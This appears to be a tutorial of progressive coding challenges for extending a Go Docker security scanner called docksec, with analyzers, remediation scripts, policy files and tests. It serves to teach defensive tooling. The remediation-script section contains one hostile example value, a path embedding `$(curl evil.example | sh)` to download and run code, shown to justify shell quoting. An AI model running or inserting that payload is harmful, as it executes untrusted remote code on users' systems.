# Hands On Challenges

These challenges are based on the actual codebase. Each one extends docksec with real security checks that matter in production environments.

Start with Level 1 if you're new to the codebase. Work through them sequentially because later challenges build on earlier concepts.

The Go snippets compile against the Docker SDK version in `go.mod`. It has two modules. What Docker sends is described by the packages below `github.com/moby/moby/api/types`, so `container.InspectResponse` is in `api/types/container` and `network.Inspect` in `api/types/network`. Requests, their options, and their results are in `github.com/moby/moby/client`. Many examples on the web still import `github.com/docker/docker`. That module ended with version 28 and gets no more fixes.

## Level 1: Add Simple Checks

These challenges teach you the analyzer pattern without requiring deep Docker or security knowledge. "Adding a New Container Check" in [03-IMPLEMENTATION.md](./03-IMPLEMENTATION.md) explains the steps that every check needs.

Run `go test ./...` after each one. A new check changes what the existing tests see, and they tell you what is left to do:

- `TestAnalyzers_SeverityMatchesControl` wants to see every CIS control you list in `Controls()` reported at least once, with the severity from the registry.
- `TestFixtures_MatchReadme` counts the findings of every file in `tests/testdata/`. If a number changes, it prints the new row for the table in the README there.

### Challenge 1.1: Detect :latest Image Tags

**What to build:**
Add a check that flags containers running images with the `:latest` tag or no tag at all.

**Why it matters:**
`docker run nginx` runs nginx:latest. Tomorrow's nginx:latest might be completely different. Version pinning prevents surprise breakage and security regressions.

A tag is a label, and whoever can push to the repository can move it. In April 2019, Docker found that somebody had been in a Docker Hub database with the data of about 190,000 accounts, including access tokens for the GitHub and Bitbucket repositories of some users. According to Docker, no official image was changed. But with access like that, an attacker can put anything behind a tag you already use. A digest such as `nginx@sha256:...` always means the same image.

**Where to start:**
File: `internal/analyzer/container.go`

Look at the `checkPrivileged()` method. Your check follows the same pattern:
```go
// internal/analyzer/container.go
func (a *ContainerAnalyzer) checkImageTag(
    target finding.Target,
    info container.InspectResponse,
) finding.Collection {
    // info.Config.Image is the name the container was started with:
    // "nginx:latest", "postgres:17.5", or "redis" (no tag)
    return nil
}
```

**Implementation steps:**

1. Parse the image name with `reference.ParseNormalizedNamed`. `checkLatestTag` in `dockerfile.go` shows how to tell a missing tag, a tag, and a digest apart
2. Create a finding if there is no tag or if the tag is `latest`, unless there is a digest
3. Use the rule ID `DS-LATEST-TAG`, the same as for Dockerfiles. No CIS control covers this. Control 5.28 sounds similar, but it is about pulling an image before you run it
4. Add call to this method in `analyzeContainer()`
5. Test: `docker create --name test nginx:latest && docksec scan --target containers --include-container test`

`docker create` is enough, because docksec looks at stopped containers too.

**Expected output:**
```
[MEDIUM  ] Container runs an image without a fixed version: nginx:latest
           Target: container:test (3f1c2a9b8d7e)
           The image behind this name changes over time. The next
           container started from it can run different software.
           Fix: Use a version tag or a digest, such as nginx:1.29.1 or
                nginx@sha256:...
```

**Hints:**
- Empty tag defaults to `:latest`, so `nginx` and `nginx:latest` are equivalent
- Searching for a `:` is not enough. `registry.example.com:5000/nginx` has one, but no tag
- Don't flag `nginx@sha256:abc123...` (digest pinning is good). In `nginx:latest@sha256:abc123...` the digest decides as well

**Going deeper:**
- `docker run 3f1c2a9b8d7e` starts an image by its ID. Make sure your check does not take the ID for a name without a tag
- `info.Image` is the ID of the image the container really runs. Compare it with the ID the tag has now (`InspectImage`), and you find containers that still run an old build

### Challenge 1.2: Check for Exposed Sensitive Ports

**What to build:**
Flag containers that publish ports like 22, 3389, or 5432 on every network interface of the host.

**Why it matters:**
`docker run -p 5432:5432 postgres` opens the database to everybody who can reach the host, not only to the host itself. A firewall managed with `ufw` does not help, because Docker diverts the traffic before those rules see it.

Automated scanners find open ports quickly. In October 2019, researchers at Unit 42 described Graboid, a worm that mined cryptocurrency on more than 2,000 Docker hosts. It got in through Docker API ports that were open to the internet.

**Where to start:**
File: `internal/analyzer/container.go`

`info.HostConfig.PortBindings` has the bindings somebody asked for. This is a map where keys are container ports and values are host bindings.
```go
// internal/analyzer/container.go
func (a *ContainerAnalyzer) checkExposedPorts(
    target finding.Target,
    info container.InspectResponse,
) finding.Collection {
    // info.HostConfig.PortBindings is a map[network.Port][]network.PortBinding.
    // For the port "5432/tcp", port.Num() returns 5432.
    // A binding has a HostIP, which is a netip.Addr, and a HostPort.
    return nil
}
```

`info.NetworkSettings.Ports` looks similar, but it has what a running container got. It is empty for a stopped container, and a port that is open on all interfaces is in there twice, once for IPv4 and once for IPv6.

**Sensitive ports to check:**
- 22 (SSH)
- 23 (Telnet)
- 3306 (MySQL)
- 5432 (PostgreSQL)
- 6379 (Redis)
- 27017 (MongoDB)
- 3389 (RDP)
- 5900 (VNC)

**Implementation steps:**

1. Create `internal/rules/ports.go` with sensitive ports map:
```go
// internal/rules/ports.go
var SensitivePorts = map[uint16]string{
    22: "SSH",
    23: "Telnet",
    // ... rest
}
```

2. Iterate over `info.HostConfig.PortBindings` and look up `port.Num()`
3. Report every binding that is open on all interfaces. That is the case if `HostIP` is `0.0.0.0` or `::`, so that `binding.HostIP.IsUnspecified()` is true, and also if nobody named an address. Then the field is empty, and `binding.HostIP.IsValid()` is false
4. Use CIS control 5.14, and add it to `Controls()`
5. The registry rates 5.14 as INFO, because so far only `compose.go` uses it, for any port that is open to everybody. An open database is worse than an open web server. Rate your findings HIGH, and change the control in `internal/benchmark/controls.go` as well

**Expected output:**
```
[HIGH    ] PostgreSQL port 5432/tcp is open to every network of the host
           Target: container:test (3f1c2a9b8d7e)
           A port that is published without an address, or on 0.0.0.0,
           is open on all network interfaces of the host. Bind it to
           one address to reduce exposure.
           Fix: Bind to a specific address: docker run -p
                127.0.0.1:8080:80 <image>
           CIS: 5.14 - Ensure that incoming container traffic is bound to a specific host interface
```

**Hints:**
- The container port says what the service is. `-p 15432:5432` is still PostgreSQL
- Put the port into the title. Two findings with the same title and target get the same ID
- Go iterates over a map in random order. Sort the ports, so that two scans print the same report

**Going deeper:**
- docksec reports every open port of a compose file as INFO. Let `checkPorts` in `compose.go` look up `SensitivePorts` as well
- Check for port ranges: `-p 8000-9000:8000-9000` becomes 1,001 entries in the map. One finding for all of them is enough
- A container with `--network host` has no bindings, and all its ports are open. What can you say about them from `info.Config.ExposedPorts`?

### Challenge 1.3: Find Unlimited Restarts

**What to build:**
Flag containers that Docker restarts without a limit.

**Why it matters:**
With `--restart=always`, Docker starts a crashed container again, no matter how often it crashes. That keeps the service up, but it also hides that something is wrong. And it helps an attacker whose exploit works one time in fifty: the other 49 attempts only crash a process that Docker starts again.

Docker waits a little longer after each crash, from 100 milliseconds up to one minute. That slows the loop down, but it does not end it. CIS control 5.15 recommends `on-failure:5`.

**Where to start:**
The policy is in `info.HostConfig.RestartPolicy`.
```go
// internal/analyzer/container.go
func (a *ContainerAnalyzer) checkRestartPolicy(
    target finding.Target,
    info container.InspectResponse,
) finding.Collection {
    policy := info.HostConfig.RestartPolicy

    switch policy.Name {
    case container.RestartPolicyAlways, container.RestartPolicyUnlessStopped:
        // Create finding
    case container.RestartPolicyOnFailure:
        // policy.MaximumRetryCount is the limit, and 0 means there is none
    }

    return nil
}
```

**Implementation steps:**

1. Report `always`, `unless-stopped`, and `on-failure` with no limit or one above 5
2. Use CIS control 5.15 with severity LOW, as in the registry, and add it to `Controls()`
3. Run the tests. `secure-container.json` in `tests/testdata/containers/` has the policy `unless-stopped`, so your check finds something in the container that is meant to be an example. Give it `on-failure` with a `MaximumRetryCount` of 5

**Expected output:**
```
[LOW     ] Ensure that the 'on-failure' container restart policy is set to '5'
           Target: container:test (3f1c2a9b8d7e)
           Unlimited restart attempts can mask underlying issues and
           enable denial of service. Limit restart attempts.
           Fix: Set restart policy: docker run --restart=on-failure:5
                <image>
           CIS: 5.15 - Ensure that the 'on-failure' container restart policy is set to '5'
```

**Hints:**
- A container without a policy has the name `no` or an empty one. Both are fine
- LOW is right here. `on-failure` does not start a container after a reboot, so many services need `unless-stopped`, and only their owner can decide whether that is worth it

**Going deeper:**
- Check compose files as well: `restart`, and `deploy.restart_policy` with `condition` and `max_attempts`
- `info.RestartCount` says how often it has happened already. A container that was restarted 4,000 times deserves more attention than its policy

## Level 2: Build New Analyzers

These challenges require understanding Docker APIs and file parsing.

### Challenge 2.1: Add Network Security Analyzer

**What to build:**
New analyzer that checks Docker network configurations for security issues.

**Security issues to detect:**
- Containers on the default bridge that can talk to each other
- Swarm overlay networks without encryption

**Why it matters:**
On the default bridge, every container can reach every port of the others. A compromised container can pivot from there.

Kinsing, a cryptomining malware that Aqua Security described in 2020, does exactly that. It gets in through an open Docker API port. A script then collects SSH keys and known hosts, and tries to spread to other containers and machines.

**Where to start:**
The analyzer needs two new requests. `internal/docker/client.go` is the only file that talks to the SDK, so add them there:
```go
// internal/docker/client.go
func (c *Client) ListNetworks(ctx context.Context) ([]network.Summary, error) {
    listCtx, cancel := context.WithTimeout(ctx, config.DefaultTimeout)
    defer cancel()

    result, err := c.api.NetworkList(listCtx, client.NetworkListOptions{})
    if err != nil {
        return nil, fmt.Errorf("listing networks: %w", err)
    }
    return result.Items, nil
}

func (c *Client) InspectNetwork(ctx context.Context, networkID string) (network.Inspect, error) {
    inspectCtx, cancel := context.WithTimeout(ctx, config.InspectTimeout)
    defer cancel()

    result, err := c.api.NetworkInspect(inspectCtx, networkID, client.NetworkInspectOptions{})
    if err != nil {
        return network.Inspect{}, fmt.Errorf("inspecting network %s: %w", networkID, err)
    }
    return result.Network, nil
}
```

Then create `internal/analyzer/network.go`. It works like the container analyzer:
```go
// internal/analyzer/network.go
type NetworkAnalyzer struct {
    client *docker.Client
}

func NewNetworkAnalyzer(client *docker.Client) *NetworkAnalyzer {
    return &NetworkAnalyzer{client: client}
}

func (a *NetworkAnalyzer) Name() string {
    return "network"
}

func (a *NetworkAnalyzer) Controls() []string {
    return []string{"2.2", "7.3"}
}

func (a *NetworkAnalyzer) Analyze(ctx context.Context) (finding.Collection, error) {
    networks, err := a.client.ListNetworks(ctx)
    if err != nil {
        return nil, err
    }

    var findings finding.Collection
    var failures []error
    for _, n := range networks {
        info, err := a.client.InspectNetwork(ctx, n.ID)
        if err != nil {
            failures = append(failures, err)
            continue
        }
        findings = append(findings, a.checkNetwork(info)...)
    }
    return findings, errors.Join(failures...)
}
```

**Checks to implement:**

1. **Default bridge (CIS 2.2):**
   - Every host has a network named `bridge`, so its existence is not a problem
   - Report it if containers are connected to it and `Options["com.docker.network.bridge.enable_icc"]` is not `"false"`

2. **Encryption check (CIS 7.3):**
   - Networks with the driver `overlay`
   - Report them if `Options` has no key named `encrypted`. Do not look at the value: `docker network create --opt encrypted` stores an empty one
   - `Ingress` marks the network that Swarm creates by itself, without encryption. Decide whether to report it

**Implementation steps:**

1. Add the two client methods and the analyzer
2. Add a `TargetNetwork` type in `internal/finding/finding.go`
3. Add the target name to `targetNames` in `internal/config/config.go`, with a `ShouldScanNetworks()` method like the ones for the other targets
4. Add to `buildAnalyzers()` in scanner.go when `ShouldScanNetworks()` is true, and name the target in the help text of `--target`
5. Teach the fake daemon in `internal/docker/dockertest` to answer `GET /{version}/networks` and `GET /{version}/networks/{id}`
6. Test with: `docksec scan --target networks`

**Expected output:**
```
[MEDIUM  ] Ensure network traffic is restricted between containers on the default bridge
           Target: network:bridge (7d1c5a2f9e4b)
           These containers can reach every port of each other: db, web
           Fix: Run the Docker daemon with --icc=false flag: dockerd
                --icc=false or set icc: false in daemon.json. Put
                containers that have to reach each other on a network
                of their own: docker network create mynet
           CIS: 2.2 - Ensure network traffic is restricted between containers on the default bridge
```

**Hints:**
- The list of networks comes without the connected containers. Only `InspectNetwork` fills in `Containers`
- `Containers` is a map. Sort the names before you print them

**Going deeper:**
- Containers on the same user-defined network reach each other as well. Find networks that connect containers of different Compose projects. The label `com.docker.compose.project` names the project
- Report networks with `EnableIPv6` as INFO. Firewall rules written for IPv4 do not cover them

### Challenge 2.2: Add Volume Security Analyzer

**What to build:**
Analyzer checking Docker volumes for secrets and leftovers.

**Security checks:**
- Files that contain credentials
- Anonymous volumes that no container uses anymore
- Volumes mounted in multiple containers (unintended sharing)

**Why it matters:**
Docker volumes persist data outside container filesystem. `docker rm` leaves the volume behind with everything the application wrote into it: database files, private keys, session tokens. An anonymous volume has 64 random characters for a name, so nobody remembers later what is in it.

**Where to start:**
Two more methods in `internal/docker/client.go`:
```go
// internal/docker/client.go
func (c *Client) ListVolumes(ctx context.Context) ([]volume.Volume, error) {
    listCtx, cancel := context.WithTimeout(ctx, config.DefaultTimeout)
    defer cancel()

    result, err := c.api.VolumeList(listCtx, client.VolumeListOptions{})
    if err != nil {
        return nil, fmt.Errorf("listing volumes: %w", err)
    }
    return result.Items, nil
}

func (c *Client) ListContainersUsing(ctx context.Context, volumeName string) ([]container.Summary, error) {
    listCtx, cancel := context.WithTimeout(ctx, config.DefaultTimeout)
    defer cancel()

    result, err := c.api.ContainerList(listCtx, client.ContainerListOptions{
        All:     true,
        Filters: client.Filters{}.Add("volume", volumeName),
    })
    if err != nil {
        return nil, fmt.Errorf("listing containers with volume %s: %w", volumeName, err)
    }
    return result.Items, nil
}
```

Then create `internal/analyzer/volume.go`. The part that reads the files is the delicate one:
```go
// internal/analyzer/volume.go
const maxFileSize = 1 << 20

func findSecrets(mountpoint string) ([]string, error) {
    root, err := os.OpenRoot(mountpoint)
    if err != nil {
        return nil, err
    }
    defer root.Close()

    var paths []string
    files := root.FS()
    err = fs.WalkDir(files, ".", func(path string, entry fs.DirEntry, err error) error {
        if err != nil || !entry.Type().IsRegular() {
            return err
        }
        info, err := entry.Info()
        if err != nil || info.Size() > maxFileSize {
            return err
        }
        content, err := fs.ReadFile(files, path)
        if err != nil {
            return err
        }
        if len(rules.DetectSecrets(string(content))) > 0 {
            paths = append(paths, path)
        }
        return nil
    })
    return paths, err
}
```

**Why `os.OpenRoot`:** a container can write whatever it wants into its volume, including a symlink to `/etc/shadow`. docksec has to run as root to read volumes, so it could follow that link. A file system from `os.OpenRoot` refuses every path that leads out of the directory.

**Checks to implement:**

1. **Secrets (HIGH):** one finding per file, with the path as its location
2. **Anonymous volumes (LOW):** Docker gives them the label `com.docker.volume.anonymous`. Report those that `ListContainersUsing` finds no container for
3. **Shared volumes (INFO):** more than one container. This is often intended, so it is a hint and not an alarm

**Expected output:**
```
[HIGH    ] Volume contains AWS Access Key ID
           Target: volume:data
           Location: /var/lib/docker/volumes/data/_data/app.env
```

**Hints:**
- `vol.Mountpoint` is the directory on the host. Only root can read it, and with a remote `DOCKER_HOST` it is on another machine. Return the error, and the report lists the volume under "Not scanned". An empty result would say that the volume is clean
- Volumes from plugins may have no directory at all (check `Driver`)
- None of this is a CIS control, so `Controls()` returns nil, and the rule IDs start with `DS-`

**Going deeper:**
- A database volume can have a million files. Set a limit, and report when you reach it
- Volumes can be network shares. Look at `vol.Options` for `type: nfs` and `type: cifs`

### Challenge 2.3: Runtime Behavior Analyzer

**What to build:**
Analyzer that looks at the processes in a container, not at its configuration.

**What to detect:**
- Processes with more capabilities than the container was given (from /proc/<pid>/status)
- Processes running as root inside container
- Network connections to unexpected addresses

**Why it matters:**
`docker inspect` tells you how a container was started, not what happened since. `docker exec --privileged web sh` starts a shell with every capability, and `docker inspect web` still says `"Privileged": false`.

Runtime security tools like Falco watch for what processes do. One of its rules detects crypto miners by looking for `stratum+tcp` in the command line, because that is how miners connect to their pool.

**Where to start:**
Docker can list the processes of a container. The IDs it returns are the ones on the host:
```go
// internal/docker/client.go
func (c *Client) ListProcesses(ctx context.Context, containerID string) ([]string, error) {
    topCtx, cancel := context.WithTimeout(ctx, config.InspectTimeout)
    defer cancel()

    top, err := c.api.ContainerTop(topCtx, containerID, client.ContainerTopOptions{
        Arguments: []string{"-eo", "pid"},
    })
    if err != nil {
        return nil, fmt.Errorf("listing processes of %s: %w", containerID, err)
    }

    var pids []string
    for _, process := range top.Processes {
        pids = append(pids, process[0])
    }
    return pids, nil
}
```

The kernel shows the capabilities of each process in `/proc`. [01-CONCEPTS.md](./01-CONCEPTS.md) explains how to read the mask:
```go
// internal/analyzer/runtime.go
const capSysAdmin = 21

func effectiveCapabilities(pid string) (uint64, error) {
    status, err := os.ReadFile("/proc/" + pid + "/status")
    if err != nil {
        return 0, err
    }
    for line := range strings.Lines(string(status)) {
        if mask, isCapEff := strings.CutPrefix(line, "CapEff:"); isCapEff {
            return strconv.ParseUint(strings.TrimSpace(mask), 16, 64)
        }
    }
    return 0, fmt.Errorf("process %s: no CapEff line", pid)
}

func hasCapability(mask uint64, number int) bool {
    return mask&(1<<number) != 0
}
```

**Implementation steps:**

1. Add a target named `runtime`, the same way as in Challenge 2.1
2. List the running containers with `ListContainers(ctx, false)`. A stopped one has no processes
3. Make sure a process belongs to the container: `/proc/<pid>/cgroup` contains the container ID
4. Report capabilities that the container was not started with. The others are findings of the container analyzer already. The kernel numbers the capabilities in `linux/capability.h`, and the entries in `internal/rules/capabilities.go` stand in the same order, from `CAP_CHOWN` with 0 to `CAP_CHECKPOINT_RESTORE` with 40
5. Read the user from the `Uid:` line of `/proc/<pid>/status`

**Try it:**
```bash
docker run -d --rm --name web alpine:3.22 sleep 300
docker exec -d --privileged web sleep 200
docksec scan --target runtime
docker stop web
```

The first `sleep` has the mask `a80425fb`, the second one `1ffffffffff`.

**Hints:**
- Step 3 is not optional. With a remote `DOCKER_HOST`, the process IDs belong to the other machine, and `/proc` shows you unrelated processes of yours
- A process can end between the two calls. `os.ErrNotExist` is not a failure
- Some files need root, such as the links in `/proc/<pid>/ns` of other users' processes. "Permission denied" means that you do not know. Don't report it as "isolated"
- `/proc/<pid>/net/tcp` has addresses in hexadecimal with the bytes reversed: `0100007F:1F90` is 127.0.0.1:8080

**Going deeper:**
- A scan sees only the moment it runs in. eBPF programs see every system call, which is how Falco works
- Compare the processes of a container with its `Entrypoint` and `Cmd`. A shell in a container that runs nginx is worth a look

## Level 3: Advanced Features

These challenges add significant functionality and require architectural changes.

### Challenge 3.1: Add Remediation Scripts

**What to build:**
Auto-generate shell scripts that fix detected issues.

**Why it matters:**
Showing the problem is good. Showing how to fix it is better. Most settings of a container cannot be changed, so a fix means replacing it, and people forget half the options when they do that by hand.

**Example:**
Finding: "Ensure that privileged containers are not used"
Generated script:
```bash
# Generated by docksec. Read it before you run it.
docker stop 'web-1'
docker rename 'web-1' 'web-1-old'
docker run --detach --name 'web-1' --cap-drop=ALL --volume '/srv/app:/app:ro' 'nginx:1.29'

# When web-1 works:
# docker rm 'web-1-old'
```

The order matters. Only one container can have the name `web-1`, so the old one has to give it up first. Renaming it is better than removing it, because it is your way back if the new one does not start.

**Where to start:**
A `Finding` knows the name of its target, but not the settings of the container. Generate the script in the analyzer, where you have the `container.InspectResponse`:
```go
// internal/analyzer/script.go
func recreateScript(info container.InspectResponse, options ...string) string {
    name := strings.TrimPrefix(info.Name, "/")

    run := []string{"docker", "run", "--detach", "--name", quote(name)}
    run = append(run, options...)
    for _, bind := range info.HostConfig.Binds {
        run = append(run, "--volume", quote(bind))
    }
    run = append(run, quote(info.Config.Image))
    for _, argument := range info.Config.Cmd {
        run = append(run, quote(argument))
    }

    return strings.Join([]string{
        "docker stop " + quote(name),
        "docker rename " + quote(name) + " " + quote(name+"-old"),
        strings.Join(run, " "),
    }, "\n")
}

func quote(value string) string {
    return "'" + strings.ReplaceAll(value, "'", `'\''`) + "'"
}
```

**Why everything is quoted:** the values come from the container you do not trust, and somebody will run the script with full access to Docker. A volume path like `/srv/$(curl evil.example | sh)` must stay a path. Inside single quotes the shell replaces nothing.

**Implementation steps:**

1. Add a `Script` field to `Finding`, and show it in the terminal and JSON reports
2. Extend `recreateScript` with everything it leaves out: ports, networks, environment, labels, restart policy, limits
3. Set the options that fix the finding. For `--privileged` that means leaving it out and adding back single capabilities if the application needs them

**Hints:**
- `info.Config.Env` can contain passwords. Write a script file with mode 0600
- `info.Config.Env` and `info.Config.Cmd` include what comes from the image. Compare them with `InspectImage`, or the new container keeps the old defaults when you update the image
- Anonymous volumes do not move to the new container by themselves. `info.Mounts` has their names
- Test generated scripts in non-production first

**Going deeper:**
- A container with the label `com.docker.compose.project` belongs to Compose. Recreating it by hand is wrong, so print what to change in the compose file
- Validate the scripts with shellcheck in a test

### Challenge 3.2: Policy-as-Code Engine

**What to build:**
Let users define custom security policies in YAML, then enforce them.

**Why it matters:**
Different environments have different requirements. Dev tolerates a missing memory limit, prod doesn't. Policies encode these rules as code, and a pull request shows who made which exception and why.

**Policy example:**
```yaml
# security-policy.yaml
name: Company Security Baseline
rules:
  - check: CIS-5.11
    severity: high

  - check: CIS-5.13
    severity: medium
    exclude: ["postgres-*", "mysql-*"]
```

`check` is a rule ID from the report. `severity` replaces the rating of docksec, and `exclude` lists names of targets the rule does not apply to.

**Where to start:**
Create `internal/policy/` package.
```go
// internal/policy/policy.go
type Policy struct {
    Name  string `yaml:"name"`
    Rules []Rule `yaml:"rules"`
}

type Rule struct {
    Check    string   `yaml:"check"`
    Severity string   `yaml:"severity"`
    Exclude  []string `yaml:"exclude"`
}

func Load(file string) (*Policy, error) {
    content, err := os.ReadFile(file)
    if err != nil {
        return nil, fmt.Errorf("reading policy: %w", err)
    }

    decoder := yaml.NewDecoder(bytes.NewReader(content))
    decoder.KnownFields(true)

    var policy Policy
    if err := decoder.Decode(&policy); err != nil {
        return nil, fmt.Errorf("parsing policy %s: %w", file, err)
    }
    for _, rule := range policy.Rules {
        if _, isKnown := finding.ParseSeverity(rule.Severity); !isKnown {
            return nil, fmt.Errorf("policy %s: unknown severity %q", file, rule.Severity)
        }
    }
    return &policy, nil
}
```

**Implementation steps:**

1. Write two methods. `Covers(f *finding.Finding) bool` is false if the rule excludes the target of the finding. `Rate(findings finding.Collection)` changes the severity of the others. `path.Match` handles the name patterns
2. Add a `--policy` flag
3. Load the file in `New` in scanner.go, next to `cfg.Validate()`, and return the error. A scan with a broken policy must not start
4. Apply it in `Run`, before the report and before `checkFailThreshold`:
```go
content, skipped := mergeResults(results)
// ... both calls of SkipContainers stay as they are
content.Filter("--cis", s.cfg.CISControls, s.isRequested)
if s.policy != nil {
    content.Filter("--policy", []string{s.cfg.Policy}, s.policy.Covers)
    s.policy.Rate(content.Findings)
}
inScope := content.Findings
```

**Hints:**
- `KnownFields(true)` turns a typo into an error. Without it, `exlude:` is ignored, and nobody notices that the exception does not work
- `Filter` counts what the policy takes out, and every report says so. Without that, an empty report could mean that there is nothing to see, or that somebody excluded everything
- Reject rules with an unknown ID. `benchmark.Get` knows all CIS controls
- `checkFailThreshold` has to see the new severities. Otherwise `--fail-on high` ignores a rule that your policy raised to HIGH

**Going deeper:**
- Give exceptions an end date, such as `until: 2027-03-31`, and report expired ones
- Some policies need new checks. A list of allowed registries is one, because no finding says where an image came from

### Challenge 3.3: Continuous Monitoring Mode

**What to build:**
A `docksec watch` command that scans every container the moment it starts.

**Why it matters:**
Somebody runs `docker run --privileged` to debug a problem and forgets about it. A nightly scan finds that container the next morning, if it still exists. A watcher reports it within a second.

**Architecture:**
```
Docker events -> inspect and analyze -> new findings -> webhook
```

**Where to start:**
Docker reports everything that happens as a stream of events. Add it to the client:
```go
// internal/docker/client.go
func (c *Client) ContainerEvents(ctx context.Context) (<-chan events.Message, <-chan error) {
    stream := c.api.Events(ctx, client.EventsListOptions{
        Filters: client.Filters{}.
            Add("type", string(events.ContainerEventType)).
            Add("event", string(events.ActionStart)),
    })
    return stream.Messages, stream.Err
}
```

`Analyze` scans all containers. For a single one, export what is already there:
```go
// internal/analyzer/container.go
func (a *ContainerAnalyzer) AnalyzeOne(ctx context.Context, containerID string) (finding.Collection, error) {
    info, err := a.client.InspectContainer(ctx, containerID)
    if err != nil {
        return nil, err
    }
    return a.analyzeContainer(info), nil
}
```

The rest is a loop:
```go
// internal/watch/watch.go
type Watcher struct {
    client     *docker.Client
    containers *analyzer.ContainerAnalyzer
    seen       map[string]bool
    alert      func(finding.Collection) error
}

func (w *Watcher) Run(ctx context.Context) error {
    messages, errs := w.client.ContainerEvents(ctx)
    for {
        select {
        case message := <-messages:
            findings, err := w.containers.AnalyzeOne(ctx, message.Actor.ID)
            if err != nil {
                continue // The container is gone already. Log it.
            }
            if err := w.alert(w.newOnes(findings)); err != nil {
                return err
            }
        case err := <-errs:
            return err
        }
    }
}

func (w *Watcher) newOnes(findings finding.Collection) finding.Collection {
    var added finding.Collection
    for _, f := range findings {
        if !w.seen[f.ID] {
            w.seen[f.ID] = true
            added = append(added, f)
        }
    }
    return added
}
```

`newOnes` works because a finding ID is a hash that stays the same between scans. A container in a restart loop starts every few seconds, but its findings are only new once.

**Implementation steps:**

1. Add the command in `cmd/docksec/main.go`, with a `--webhook` flag
2. Scan all containers before the loop, so that `seen` knows what was there
3. When the stream ends with an error, connect again and scan everything. You missed all events in between
4. Send the alert with `http.Client` and a timeout. Use `findings.BySeverity` to send only what somebody should wake up for

**Hints:**
- Docker keeps 1,024 events for a listener that is busy and drops the next ones. If the webhook is slow, send from a second goroutine
- A container that is recreated gets a new ID, and with it new findings. That is usually what you want
- `seen` only grows. Listen for the `destroy` event too, and forget the findings of that container

**Going deeper:**
- Save `seen` to disk, so that a restart of the watcher does not repeat every alert
- Export the number of findings per severity as Prometheus metrics

## Level 4: Production Readiness

These challenges make docksec production-grade.

### Challenge 4.1: Inspect Containers in Parallel

**What to build:**
Send several inspect requests at once, so that scanning a remote Docker host does not take minutes.

**Why it matters:**
The container analyzer inspects one container after the other. On a local daemon that is fast enough. With 25 milliseconds to the daemon, 1,000 containers take 26 seconds, and `--workers` does not change it. [02-ARCHITECTURE.md](./02-ARCHITECTURE.md) explains why.

**Where to start:**
The loop in `Analyze` in `internal/analyzer/container.go`. Give every goroutine its own slot in the results, as `runAnalyzers` in scanner.go does:
```go
results := make([]finding.Collection, len(containers))
failures := make([]error, len(containers))

var g errgroup.Group
g.SetLimit(config.InspectConcurrency)
for i, c := range containers {
    if a.skip(c.Names) {
        continue
    }
    g.Go(func() error {
        info, err := a.client.InspectContainer(ctx, c.ID)
        switch {
        case errdefs.IsNotFound(err):
        case err != nil:
            failures[i] = err
        default:
            results[i] = a.analyzeContainer(info)
        }
        return nil
    })
}
_ = g.Wait()

failures = append(failures, a.reportMissing(containers)...)
return slices.Concat(results...), errors.Join(failures...)
```

**What to expect:**

1,000 containers with 25 ms per request, measured with a fake daemon:

| Requests at once | Time |
|------------------|------|
| 1 | 25.6 s |
| 5 | 5.2 s |
| 10 | 2.6 s |
| 20 | 1.3 s |
| 50 | 0.6 s |

**Implementation steps:**

1. Measure first, with a daemon that answers slowly. Add a delay to `internal/docker/dockertest`
2. Add the constant, and rewrite the loop
3. Compare the reports of both versions. They must have the same findings in the same order
4. Run `go test -race ./internal/analyzer/`
5. Do the same for images. That loop has two requests per image

**Hints:**
- Do not append to a shared slice. It is a data race, and the order would change with every run
- Do not return the error from the goroutine. `g.Wait()` keeps only the first one, and every container that could not be scanned belongs in the report
- Choose a limit. Every request is work for a daemon that also has to run the containers

**Going deeper:**
- Profile before you optimize anything else: write a benchmark for `analyzeContainer`, run it with `go test -bench . -cpuprofile cpu.prof ./internal/analyzer/`, and look at the result with `go tool pprof cpu.prof`. Do the map lookups and string conversions matter at all, compared to one request?

### Challenge 4.2: Test Against Real Docker and Hostile Input

**What to build:**
Tests for the two things the existing ones cannot find: differences between the fake daemon and a real one, and input nobody thought of.

**Why it matters:**
The test suite runs more than 90% of the code, but all of it against a fake daemon. If Docker answers differently than the fake, every test still passes. And the parsers read files that somebody else wrote.

**Test against a real daemon:**

Put the test into its own package. The `TestMain` functions in the other packages point every client at the fake daemon.
```go
//go:build realdocker

package realdocker

import (
    "context"
    "testing"

    "github.com/moby/moby/api/types/container"
    "github.com/moby/moby/client"
    "github.com/stretchr/testify/assert"
    "github.com/stretchr/testify/require"

    "github.com/CarterPerez-dev/docksec/internal/analyzer"
    "github.com/CarterPerez-dev/docksec/internal/config"
    "github.com/CarterPerez-dev/docksec/internal/docker"
)

const (
    testImage = "alpine:3.22"
    testName  = "docksec-test-privileged"
)

func TestContainerAnalyzer_PrivilegedContainer(t *testing.T) {
    api, err := client.New(client.FromEnv)
    require.NoError(t, err)

    created, err := api.ContainerCreate(t.Context(), client.ContainerCreateOptions{
        Name:       testName,
        Image:      testImage,
        HostConfig: &container.HostConfig{Privileged: true},
    })
    require.NoError(t, err)
    t.Cleanup(func() {
        _, _ = api.ContainerRemove(
            context.Background(),
            created.ID,
            client.ContainerRemoveOptions{Force: true},
        )
    })

    docksec, err := docker.NewClient()
    require.NoError(t, err)
    cfg := config.New()
    cfg.IncludeContainers = []string{testName}
    findings, err := analyzer.NewContainerAnalyzer(docksec, cfg).
        Analyze(t.Context())
    require.NoError(t, err)

    var rules []string
    for _, f := range findings {
        rules = append(rules, f.RuleID)
    }
    assert.Contains(t, rules, "CIS-5.5")
}
```

Save it as `tests/realdocker/container_test.go`, and run it with:
```bash
docker pull alpine:3.22
go test -tags realdocker ./tests/realdocker/
```

The build tag keeps it out of a plain `go test ./...`, so the other tests still work without Docker. The container is created but never started: docksec reads its configuration, and nothing privileged runs on your machine.

**Fuzz the parsers:**
```go
// internal/parser/fuzz_test.go
func FuzzParseDockerfile(f *testing.F) {
    f.Add("FROM alpine:3.22\nRUN echo hello")
    f.Add("FROM golang:1.26 AS build\nFROM build\nUSER app")
    f.Add("ARG BASE=alpine\nFROM ${BASE}\nENV A=1 B=\"x y\"")

    f.Fuzz(func(t *testing.T, content string) {
        ast, err := ParseDockerfileReader("Dockerfile", strings.NewReader(content))
        if err != nil {
            return
        }
        ast.EffectiveCommands("USER")
        for _, cmd := range ast.Commands {
            cmd.Variables()
        }
    })
}
```

Go changes the examples at random and reports input that makes the code panic. An error is fine, because most random text is not a Dockerfile.
```bash
go test -fuzz=FuzzParseDockerfile -fuzztime=1m ./internal/parser/
```

**Implementation steps:**

1. Add a real container for every container check, and compare the findings with those for the fixtures in `tests/testdata/containers/`
2. Fuzz `ParseComposeTree` the same way
